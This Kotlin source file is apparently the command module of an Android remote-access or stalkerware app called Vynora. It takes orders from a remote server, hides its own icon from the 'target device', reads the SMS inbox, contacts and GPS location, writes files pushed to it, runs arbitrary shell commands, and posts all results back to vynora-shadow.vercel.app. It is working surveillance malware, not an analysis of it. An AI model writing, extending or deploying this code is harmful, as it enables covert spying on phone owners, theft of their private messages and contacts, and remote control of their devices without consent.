package com.vynora.monitor

import android.Manifest
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.location.LocationManager
import android.media.AudioAttributes
import android.media.MediaPlayer
import android.os.BatteryManager
import android.os.Environment
import android.util.Base64
import androidx.core.content.ContextCompat
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.BufferedReader
import java.io.File
import java.io.FileOutputStream
import java.io.IOException
import java.io.InputStreamReader
import java.util.concurrent.TimeUnit

object CommandExecutor {
    private val API_BASE = "https://vynora-shadow.vercel.app"

    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    // MediaPlayer di-guard supaya aman dari multiple command threads
    @Volatile private var mediaPlayer: MediaPlayer? = null
    private val audioLock = Any()

    fun execute(context: Context, deviceId: String, action: String, payload: JSONObject) {
        Thread {
            var resultOutput = ""
            var isError = false
            try {
                if (action == "shell") {
                    val cmd = payload.optString("command").trim()
                    resultOutput = when {
                        cmd == "help" -> printHelp()
                        cmd == "get_sms" -> readSms(context)
                        cmd == "get_contacts" -> readContacts(context)
                        cmd == "get_battery" -> getBatteryLevel(context)
                        cmd == "get_location" -> getLocation(context)
                        cmd == "hide_app" -> hideApp(context)
                        cmd == "show_app" -> showApp(context)
                        cmd.startsWith("open ") -> openApp(context, cmd.replace("open ", ""))
                        cmd.startsWith("play_audio ") -> playAudio(cmd.replace("play_audio ", "").trim())
                        cmd == "stop_audio" -> stopAudio()
                        else -> runShellCommand(cmd)
                    }
                } else if (action == "transfer_file") {
                    resultOutput = saveFile(
                        payload.optString("filename"),
                        payload.optString("data")
                    )
                } else {
                    resultOutput = "Error: Unknown command"
                    isError = true
                }
            } catch (e: Throwable) {
                resultOutput = "Crash prevented: ${e.localizedMessage}"
                isError = true
            }

            if (resultOutput.startsWith("Error") || resultOutput.startsWith("Failed")) {
                isError = true
            }

            sendResultToServer(deviceId, resultOutput, isError)
        }.start()
    }

    private fun printHelp(): String = """
        === VYNORA SHELL HELP ===
        [1] help                : Show this menu.
        [2] get_battery         : Target battery percentage.
        [3] get_location        : Last known GPS coordinates.
        [4] get_sms             : Last 10 SMS messages.
        [5] get_contacts        : First 20 contacts.
        [6] hide_app / show_app : Hide or show the Vynora icon.
        [7] open <package>      : Launch app (e.g. open com.whatsapp).
        [8] play_audio <path>   : Play audio file (e.g. play_audio /sdcard/Download/song.mp3).
        [9] stop_audio          : Stop audio playback.
        [10] Any Linux command  : pm list packages, ls -la /sdcard/, etc.
        =========================
    """.trimIndent()

    // ==========================================
    // AUDIO PLAYER (thread-safe)
    // ==========================================

    private fun playAudio(filePath: String): String {
        synchronized(audioLock) {
            return try {
                stopAudioInternal()
                mediaPlayer = MediaPlayer().apply {
                    setAudioAttributes(
                        AudioAttributes.Builder()
                            .setContentType(AudioAttributes.CONTENT_TYPE_MUSIC)
                            .setUsage(AudioAttributes.USAGE_MEDIA)
                            .build()
                    )
                    setDataSource(filePath)
                    prepare()
                    start()
                }
                "Playing audio: $filePath"
            } catch (e: Exception) {
                "Error playing audio: ${e.message} (check file path)"
            }
        }
    }

    private fun stopAudio(): String {
        synchronized(audioLock) {
            return stopAudioInternal()
        }
    }

    private fun stopAudioInternal(): String {
        return try {
            mediaPlayer?.let {
                if (it.isPlaying) it.stop()
                it.release()
            }
            mediaPlayer = null
            "Audio stopped."
        } catch (e: Exception) {
            "Error stopping audio: ${e.message}"
        }
    }

    // ==========================================
    // SHELL
    // ==========================================

    private fun runShellCommand(command: String): String {
        val output = StringBuilder()
        try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", command))
            val reader = BufferedReader(InputStreamReader(process.inputStream))
            val errorReader = BufferedReader(InputStreamReader(process.errorStream))

            var line: String?
            while (reader.readLine().also { line = it } != null) {
                output.append(line).append("\n")
            }
            while (errorReader.readLine().also { line = it } != null) {
                output.append(line).append("\n")
            }
            process.waitFor()

            return if (output.isEmpty()) "Command executed (success, no output)." else output.toString()
        } catch (e: Exception) {
            return "Error executing shell: ${e.message}"
        }
    }

    // ==========================================
    // DEVICE INFO
    // ==========================================

    private fun getBatteryLevel(context: Context): String {
        return try {
            val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            var level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
            if (level == Int.MIN_VALUE || level <= 0) {
                val intent = context.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
                val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
                val levelExtra = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
                level = if (scale > 0 && levelExtra >= 0) (levelExtra * 100 / scale) else 0
            }
            "Target battery: $level%"
        } catch (e: Exception) {
            "Error reading battery: ${e.message}"
        }
    }

    private fun getLocation(context: Context): String {
        return try {
            val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            var bestLocation: android.location.Location? = null
            for (provider in lm.getProviders(true)) {
                val loc = lm.getLastKnownLocation(provider)
                if (loc != null) {
                    if (bestLocation == null || loc.accuracy < bestLocation.accuracy) {
                        bestLocation = loc
                    }
                }
            }
            if (bestLocation != null) {
                "Location found:\nLatitude: ${bestLocation.latitude}\nLongitude: ${bestLocation.longitude}\nAccuracy: ${bestLocation.accuracy} m\nSource: ${bestLocation.provider}\nTime: ${java.util.Date(bestLocation.time)}"
            } else {
                "Failed to get location.\nEnsure GPS is enabled and 'Allow all the time' permission is granted."
            }
        } catch (e: SecurityException) {
            "Error: Location permission was denied by the system."
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    // ==========================================
    // APP CONTROL
    // ==========================================

    private fun openApp(context: Context, packageName: String): String {
        return try {
            val trimmed = packageName.trim()
            val intent = context.packageManager.getLaunchIntentForPackage(trimmed)
            if (intent != null) {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_RESET_TASK_IF_NEEDED)
                context.startActivity(intent)
                return "Launched app on target: $trimmed (direct)"
            }
            val process = Runtime.getRuntime().exec(
                arrayOf("sh", "-c", "monkey -p $trimmed -c android.intent.category.LAUNCHER 1")
            )
            process.waitFor()
            if (process.exitValue() == 0) {
                "Launched app on target: $trimmed (shell)"
            } else {
                "Failed: app $trimmed is not installed or has no launcher."
            }
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun hideApp(context: Context): String {
        return try {
            val componentName = ComponentName(context, MainActivity::class.java)
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            "Vynora icon hidden from target device."
        } catch (e: Exception) {
            "Error: failed to hide: ${e.message}"
        }
    }

    private fun showApp(context: Context): String {
        return try {
            val componentName = ComponentName(context, MainActivity::class.java)
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
            "Vynora icon restored on target device."
        } catch (e: Exception) {
            "Error: failed to restore: ${e.message}"
        }
    }

    // ==========================================
    // SMS / CONTACTS
    // ==========================================

    private fun readSms(context: Context): String {
        if (ContextCompat.checkSelfPermission(
                context, Manifest.permission.READ_SMS
            ) != PackageManager.PERMISSION_GRANTED
        ) {
            return "Error: SMS permission not granted. Tap 'Grant Permissions' in Vynora on the target device."
        }

        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(
                android.net.Uri.parse("content://sms/inbox"),
                null,
                null,
                null,
                "date DESC LIMIT 10"
            )
            if (cursor == null) return "Error: SMS cursor null (system denied access)."

            cursor.use {
                if (it.moveToFirst()) {
                    val addressIdx = it.getColumnIndex("address")
                    val bodyIdx = it.getColumnIndex("body")
                    if (addressIdx < 0 || bodyIdx < 0) return "Error: SMS columns not found."

                    do {
                        sb.append("From: ${it.getString(addressIdx) ?: "Unknown"}\n")
                        sb.append("Message: ${it.getString(bodyIdx) ?: ""}\n")
                        sb.append("-------------------\n")
                    } while (it.moveToNext())
                } else {
                    return "No SMS found in target inbox."
                }
            }
        } catch (e: Exception) {
            return "Error: failed to read SMS (${e.message})"
        }
        return if (sb.isEmpty()) "Inbox is empty." else sb.toString()
    }

    private fun readContacts(context: Context): String {
        if (ContextCompat.checkSelfPermission(
                context, Manifest.permission.READ_CONTACTS
            ) != PackageManager.PERMISSION_GRANTED
        ) {
            return "Error: Contacts permission not granted. Tap 'Grant Permissions' in Vynora on the target device."
        }

        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null,
                null,
                null,
                null
            )
            if (cursor == null) return "Error: Contacts cursor null (system denied access)."

            cursor.use {
                if (it.moveToFirst()) {
                    val nameIdx = it.getColumnIndex(
                        android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME
                    )
                    val numberIdx = it.getColumnIndex(
                        android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER
                    )
                    if (nameIdx < 0 || numberIdx < 0) return "Error: Contact columns not found."

                    var count = 0
                    do {
                        if (count >= 20) break
                        sb.append("${it.getString(nameIdx) ?: "Unnamed"} : ${it.getString(numberIdx) ?: "-"}\n")
                        count++
                    } while (it.moveToNext())
                } else {
                    return "No contacts found on target device."
                }
            }
        } catch (e: Exception) {
            return "Error: failed to read contacts (${e.message})"
        }
        return if (sb.isEmpty()) "Contact list is empty." else sb.toString()
    }

    // ==========================================
    // FILE TRANSFER
    // ==========================================

    private fun saveFile(filename: String, base64Data: String): String {
        return try {
            val decodedBytes = Base64.decode(base64Data, Base64.DEFAULT)
            val vynoraDir = File(
                Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
                "Vynora"
            )
            if (!vynoraDir.exists()) vynoraDir.mkdirs()
            val file = File(vynoraDir, filename)
            val fos = FileOutputStream(file)
            fos.write(decodedBytes)
            fos.close()
            "File saved on target: ${file.absolutePath}"
        } catch (e: Exception) {
            "Error: failed to save file (${e.message})"
        }
    }

    // ==========================================
    // RESULT REPORTING
    // ==========================================

    private fun sendResultToServer(deviceId: String, output: String, isError: Boolean) {
        try {
            val json = JSONObject().apply {
                put("device_id", deviceId)
                put("status", if (isError) "error" else "success")
                put("output", output)
            }
            val body = json.toString().toRequestBody("application/json".toMediaType())
            val req = Request.Builder().url("$API_BASE/api/terminal/return").post(body).build()
            client.newCall(req).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) { response.close() }
            })
        } catch (_: Exception) {}
    }
}
